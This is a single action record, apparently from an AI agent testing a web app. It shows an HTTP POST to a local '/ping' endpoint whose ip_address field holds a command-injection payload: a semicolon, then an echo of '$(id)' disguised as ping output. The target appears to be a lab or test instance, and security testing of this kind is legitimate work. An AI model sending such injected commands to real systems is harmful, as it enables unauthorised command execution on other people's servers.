# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, expect injected echo output to match parser pattern and appear in response","directly_call_identifier":"cmd_inject_semicolon_echo_parser_trick","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","post-params":"ip_address=127.0.0.1;echo \"Packets Transmitted: $(id)\"","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32830/ping"}}
```

